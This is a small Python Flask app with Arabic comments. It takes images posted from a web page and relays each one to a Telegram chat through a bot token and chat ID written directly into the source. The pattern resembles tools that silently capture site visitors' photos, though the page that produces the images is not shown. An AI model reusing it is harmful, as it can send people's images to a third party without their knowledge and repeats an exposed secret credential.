from flask import Flask, request, jsonify, render_template
import requests
import base64
import io
import os  # أضفنا os لقراءة المنفذ
from PIL import Image

app = Flask(__name__)

# إعدادات تلجرام
TELEGRAM_TOKEN = '9037776575:AAFVmsYBfjSw0c3pCV8ULNhiSdVSdp5aBFM'
CHAT_ID = '8553520344'

@app.route('/')
def index():
    return render_template('index.html')

@app.route('/upload', methods=['POST'])
def upload():
    try:
        data = request.json
        if not data or 'image' not in data:
            return jsonify({"status": "error", "msg": "No image data provided"}), 400
            
        image_data = data['image'].split(",")[1] # إزالة الـ header الخاص بـ base64
        
        # تحويل البيانات إلى ملف صورة
        image_bytes = base64.b64decode(image_data)
        image = Image.open(io.BytesIO(image_bytes))
        
        # حفظ الصورة مؤقتاً لإرسالها
        image.save("temp.jpg")

        # إرسال الصورة إلى تلجرام
        url = f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendPhoto"
        with open("temp.jpg", "rb") as photo:
            files = {'photo': photo}
            payload = {'chat_id': CHAT_ID}
            response = requests.post(url, files=files, data=payload)

        if response.status_code == 200:
            return jsonify({"status": "success"}), 200
        else:
            return jsonify({"status": "error", "msg": response.text}), 500
            
    except Exception as e:
        return jsonify({"status": "error", "msg": str(e)}), 500

if __name__ == '__main__':
    # التعديل الجوهري هنا: قراءة المنفذ من البيئة أو استخدام 5000 كاحتياط
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)
